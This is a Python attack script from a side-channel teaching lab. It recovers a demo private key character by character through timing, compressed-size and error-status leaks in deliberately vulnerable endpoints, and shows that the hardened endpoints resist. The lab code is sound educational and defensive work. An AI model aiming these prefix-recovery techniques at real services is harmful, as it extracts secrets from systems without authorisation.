#!/usr/bin/env python3
"""Side-channel attacks against the postq-sidechannel-lab service.

Recovers the demo wrapper key (``DEMO_PRIVATE_KEY``) from the *vulnerable*
endpoints through three different side channels, and shows that each *hardened*
endpoint resists the same attack:

    time  — how long the response takes        (/vulnerable/decaps)
    size  — how big the compressed response is  (/vulnerable/decaps-size)
    error — which validity answer comes back    (/vulnerable/decaps-error)

SAFETY / SCOPE
--------------
This script only targets the local or user-deployed lab endpoint. Never point it
at any real service. It does NOT break ML-KEM — it exploits a deliberately
vulnerable demo wrapper that you run yourself.

Usage:
    python attack.py --base-url http://localhost:8080                 # time (default)
    python attack.py --base-url http://localhost:8080 --mode all      # all 3 channels
    python attack.py --base-url https://<app>.azurecontainerapps.io --mode all --samples 10
    python attack.py --mode size --distribution                       # show the size ladder

Recovery strategy (shared by all three channels):
    Discover the secret one position at a time. For each position, try every
    candidate next-character and keep the one that optimises the channel's
    observable:

        time  -> the SLOWEST candidate  (correct prefix does more secret work)
        size  -> the SMALLEST candidate (correct prefix compresses better)
        error -> the candidate that returns the "valid-prefix" status

        pos=0 best='p' recovered='p' ...
        pos=1 best='q' recovered='pq' ...

    Stop once no candidate stands out (which is also why the hardened endpoints
    recover nothing). For the noisy *time* channel we average several samples per
    candidate; *size* and *error* are deterministic and need only one.
"""

import argparse
import base64
import os
import random
import statistics
import sys
import time

import requests

# lowercase letters + digits + dash + underscore
ALPHABET = "abcdefghijklmnopqrstuvwxyz0123456789-_"

# Per-channel (vulnerable, hardened) endpoint paths.
CHANNELS = {
    "time": ("/vulnerable/decaps", "/hardened/decaps"),
    "size": ("/vulnerable/decaps-size", "/hardened/decaps-size"),
    "error": ("/vulnerable/decaps-error", "/hardened/decaps-error"),
}

# Status code the vulnerable error endpoint returns for a correct, non-empty
# prefix (the "valid-prefix" tell, i.e. it reached the simulated MAC stage).
ERROR_VALID_CODE = 422

# TIME channel: how many times larger than the candidate-noise spread the winner
# must be to count as a real signal. Rejects network jitter on hardened/remote
# endpoints without a hand-tuned absolute threshold.
NOISE_MARGIN = 3.0

# A fixed dummy ciphertext. Its decode cost is constant across candidates, so it
# does not affect the per-candidate timing comparison.
DUMMY_CIPHERTEXT_B64 = base64.b64encode(b"postq-sidechannel-lab/demo-ciphertext").decode()


def measure(session: requests.Session, url: str, key_guess: str, timeout: float) -> float:
    """Send one request and return the round-trip latency in seconds."""
    payload = {"ciphertext_b64": DUMMY_CIPHERTEXT_B64, "key_guess": key_guess}
    start = time.perf_counter()
    session.post(url, json=payload, timeout=timeout)
    return time.perf_counter() - start


def summarize(values, kind: str) -> float:
    if kind == "min":
        return min(values)
    if kind == "mean":
        return statistics.fmean(values)
    return statistics.median(values)


def recover_key(
    session: requests.Session,
    url: str,
    *,
    samples: int,
    max_len: int,
    stat: str,
    timeout: float,
    threshold_s: float,
) -> str:
    """Recover the secret one character at a time from timing measurements."""
    recovered = ""
    accepted_deltas = []  # per-character signal sizes accepted so far
    for pos in range(max_len):
        # Round-robin: each round measures every candidate once, in randomized
        # order. This spreads any slow latency drift evenly across candidates.
        latencies = {c: [] for c in ALPHABET}
        for _ in range(samples):
            order = list(ALPHABET)
            random.shuffle(order)
            for c in order:
                latencies[c].append(measure(session, url, recovered + c, timeout))

        medians = {c: summarize(latencies[c], stat) for c in ALPHABET}
        best = max(medians, key=medians.get)
        best_median = medians[best]

        # Baseline = the 90th percentile of ALL candidate latencies. A real leak
        # lifts exactly ONE candidate (the correct next character) above the
        # whole pack, so best - p90 is about one delay. Using a high percentile
        # — rather than the mean, the median, or the single runner-up — is robust
        # both ways: it ignores a handful of noisy candidates, yet collapses to
        # ~0 when nothing truly leads. That is what makes recovery stop cleanly
        # at the end of the secret and recover nothing from the hardened endpoint.
        ordered = sorted(medians.values())
        p50 = ordered[len(ordered) // 2]
        p90 = ordered[int(0.9 * (len(ordered) - 1))]
        delta = best_median - p90

        # Noise scale = spread of the non-winning pack (p90 - p50). On a real
        # leak the single winner towers far above this spread; on a hardened or
        # exhausted endpoint the "winner" is just the noisiest candidate, so its
        # delta is the SAME scale as the spread. Requiring the winner to beat a
        # multiple of the noise rejects network jitter (e.g. a remote hardened
        # endpoint whose latencies swing tens of ms) without needing a hand-tuned
        # absolute threshold — this is what stops phantom characters over the
        # internet. The absolute floor only guards the (rare) zero-noise case.
        noise_bar = NOISE_MARGIN * max(0.0, p90 - p50)
        if not accepted_deltas:
            required = max(threshold_s, noise_bar)
        else:
            required = max(0.5 * statistics.median(accepted_deltas), noise_bar)

        if delta < required:
            # No single candidate stood out. Either we reached the end of the
            # secret, or the endpoint is hardened (uniform timing).
            print(
                f"pos={pos} no timing signal "
                f"(delta={delta * 1000:.1f} ms < {required * 1000:.1f} ms) — stopping"
            )
            break

        recovered += best
        accepted_deltas.append(delta)
        print(
            f"pos={pos} best={best!r} recovered={recovered!r} "
            f"median={best_median * 1000:.1f} ms delta={delta * 1000:.1f} ms"
        )

    return recovered


def measure_size(session: requests.Session, url: str, key_guess: str, timeout: float) -> int:
    """Send one request and return the (compressed) response length in bytes."""
    payload = {"ciphertext_b64": DUMMY_CIPHERTEXT_B64, "key_guess": key_guess}
    r = session.post(url, json=payload, timeout=timeout)
    cl = r.headers.get("Content-Length")
    # No Content-Encoding is set, so requests does not decompress: len(content)
    # equals the bytes on the wire, matching Content-Length.
    return int(cl) if cl is not None else len(r.content)


def recover_key_size(
    session: requests.Session,
    url: str,
    *,
    max_len: int,
    timeout: float,
    min_delta_bytes: float,
) -> str:
    """Recover the secret from compressed RESPONSE LENGTH (CRIME/BREACH).

    The compressed length is deterministic (no network noise), so a single
    request per candidate suffices. The correct next character compresses best,
    so it is the unique minimum; at the end of the secret no candidate stands
    out and recovery stops.
    """
    recovered = ""
    for pos in range(max_len):
        lengths = {c: measure_size(session, url, recovered + c, timeout) for c in ALPHABET}
        best = min(lengths, key=lengths.get)
        best_len = lengths[best]
        baseline = statistics.median(lengths.values())
        delta = baseline - best_len  # how many bytes smaller than a typical guess

        if delta < min_delta_bytes:
            print(
                f"pos={pos} no size signal "
                f"(baseline-min={delta:.0f} B < {min_delta_bytes:.0f} B) — stopping"
            )
            break

        recovered += best
        print(
            f"pos={pos} best={best!r} recovered={recovered!r} "
            f"len={best_len} B (baseline {baseline:.0f} B, -{delta:.0f} B)"
        )

    return recovered


def probe_status(session: requests.Session, url: str, key_guess: str, timeout: float) -> int:
    """Send one request and return the HTTP status code (the error-channel tell)."""
    payload = {"ciphertext_b64": DUMMY_CIPHERTEXT_B64, "key_guess": key_guess}
    return session.post(url, json=payload, timeout=timeout).status_code


def recover_key_error(
    session: requests.Session,
    url: str,
    *,
    max_len: int,
    timeout: float,
) -> str:
    """Recover the secret from the ERROR/validity oracle (Bleichenbacher shape).

    Deterministic: exactly one candidate per position returns the "valid-prefix"
    status (``ERROR_VALID_CODE``); we take it and move on. One request per
    candidate, no sampling. When no candidate returns that status we have either
    reached the end of the secret or hit the hardened (uniform-error) endpoint.
    """
    recovered = ""
    for pos in range(max_len):
        winner = None
        for c in ALPHABET:
            if probe_status(session, url, recovered + c, timeout) == ERROR_VALID_CODE:
                winner = c
                break
        if winner is None:
            print(f"pos={pos} no valid-prefix answer (all != {ERROR_VALID_CODE}) — stopping")
            break
        recovered += winner
        print(
            f"pos={pos} best={winner!r} recovered={recovered!r} "
            f"(HTTP {ERROR_VALID_CODE} = prefix valid)"
        )

    return recovered


def _prefix_ladder(secret_hint: str):
    """Build (label, guess) cases with growing correct prefixes for any length."""
    n = len(secret_hint)
    prefixes = sorted({1, max(1, n // 2), max(1, n - 1)}) if n else []
    cases = [("wrong first char", "~" + secret_hint[1:])]
    cases += [(f"correct {p}-char prefix", secret_hint[:p]) for p in prefixes]
    cases.append(("full secret", secret_hint))
    return cases


def show_distribution(
    session: requests.Session,
    base_url: str,
    mode: str,
    secret_hint: str,
    samples: int,
    stat: str,
    timeout: float,
) -> None:
    """Print the channel's observable for guesses with growing correct prefixes.

    Makes the leak visually obvious: on the vulnerable endpoint the observable
    climbs (time/size) or flips (error) with the correct-prefix length, while the
    hardened endpoint stays flat.
    """
    cases = _prefix_ladder(secret_hint)
    vuln_ep, hard_ep = CHANNELS[mode]
    titles = {"time": "Timing", "size": "Compressed-size", "error": "Error-status"}
    for label, endpoint in (("VULNERABLE", vuln_ep), ("HARDENED", hard_ep)):
        url = base_url + endpoint
        print(f"\n{titles[mode]} distribution — {label} ({endpoint}):")
        for case_label, guess in cases:
            if mode == "time":
                lat = [measure(session, url, guess, timeout) for _ in range(samples)]
                obs = f"median={summarize(lat, stat) * 1000:7.1f} ms"
            elif mode == "size":
                obs = f"len={measure_size(session, url, guess, timeout):4d} B"
            else:  # error
                obs = f"HTTP {probe_status(session, url, guess, timeout)}"
            print(f"  {case_label:22s} {obs}  (guess={guess!r})")


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="Side-channel attacks (time/size/error) against the postq-sidechannel-lab service.",
    )
    parser.add_argument(
        "--base-url",
        default=os.environ.get("BASE_URL", "http://localhost:8080"),
        help="Base URL of the lab service (default: http://localhost:8080).",
    )
    parser.add_argument(
        "--mode", choices=["time", "size", "error", "all"], default="time",
        help="Which side channel to attack (default: time). 'all' runs every channel.",
    )
    parser.add_argument(
        "--samples", type=int, default=6,
        help="Round-robin rounds per character for the TIME channel (default: 6; try 5-10).",
    )
    parser.add_argument(
        "--max-len", type=int, default=40,
        help="Maximum secret length to attempt (default: 40).",
    )
    parser.add_argument(
        "--stat", choices=["median", "min", "mean"], default="median",
        help="Statistic used to rank candidates (default: median).",
    )
    parser.add_argument(
        "--threshold-ms", type=float, default=5.0,
        help="TIME channel: min latency advantage over the pack (ms) for a hit (default: 5).",
    )
    parser.add_argument(
        "--min-size-delta", type=float, default=3.0,
        help="SIZE channel: min bytes the winner must be below the baseline (default: 3).",
    )
    parser.add_argument(
        "--timeout", type=float, default=30.0,
        help="Per-request HTTP timeout in seconds (default: 30).",
    )
    parser.add_argument(
        "--only", choices=["vulnerable", "hardened"], default=None,
        help="Attack only one endpoint (default: attack both).",
    )
    parser.add_argument(
        "--distribution", action="store_true",
        help="Also print the observable-vs-prefix ladder for each attacked channel.",
    )
    parser.add_argument(
        "--secret-hint", default="pq-key",
        help="Known/recovered secret used to build the distribution ladder.",
    )
    return parser


def attack_channel(session, base, mode, args):
    """Run one channel against the vulnerable and/or hardened endpoint."""
    vuln_ep, hard_ep = CHANNELS[mode]
    vuln_recovered = ""
    hard_recovered = ""

    def run(endpoint):
        url = base + endpoint
        if mode == "time":
            return recover_key(
                session, url, samples=args.samples, max_len=args.max_len,
                stat=args.stat, timeout=args.timeout,
                threshold_s=args.threshold_ms / 1000.0,
            )
        if mode == "size":
            return recover_key_size(
                session, url, max_len=args.max_len, timeout=args.timeout,
                min_delta_bytes=args.min_size_delta,
            )
        return recover_key_error(session, url, max_len=args.max_len, timeout=args.timeout)

    if args.only in (None, "vulnerable"):
        print(f"\n== [{mode}] Attacking VULNERABLE endpoint: {base}{vuln_ep} ==")
        vuln_recovered = run(vuln_ep)
    if args.only in (None, "hardened"):
        print(f"\n== [{mode}] Attacking HARDENED endpoint: {base}{hard_ep} ==")
        hard_recovered = run(hard_ep)

    if args.distribution:
        hint = vuln_recovered or args.secret_hint
        show_distribution(session, base, mode, hint, max(args.samples, 8), args.stat, args.timeout)

    return vuln_recovered, hard_recovered


def main(argv=None) -> int:
    args = build_parser().parse_args(argv)
    base = args.base_url.rstrip("/")
    session = requests.Session()

    # Warm up the connection + worker so the first real measurement is not skewed.
    try:
        for _ in range(5):
            measure(session, base + "/vulnerable/decaps", "warmup", args.timeout)
    except requests.RequestException as exc:
        print(f"ERROR: cannot reach {base}: {exc}", file=sys.stderr)
        return 1

    modes = list(CHANNELS) if args.mode == "all" else [args.mode]
    results = {}
    for mode in modes:
        results[mode] = attack_channel(session, base, mode, args)

    print("\n==================== SUMMARY ====================")
    print(f"{'channel':8s} {'vulnerable recovered':24s} hardened recovered")
    for mode in modes:
        vuln, hard = results[mode]
        print(f"{mode:8s} {(vuln or '(none)'):24s} {hard or '(none)'}")
    print(
        "\nConclusion: each vulnerable wrapper leaked the same private key through a\n"
        "different observable (time / size / error); each hardened wrapper removed it.\n"
        "This does not break ML-KEM — it shows a PQC service wrapper leaking material."
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
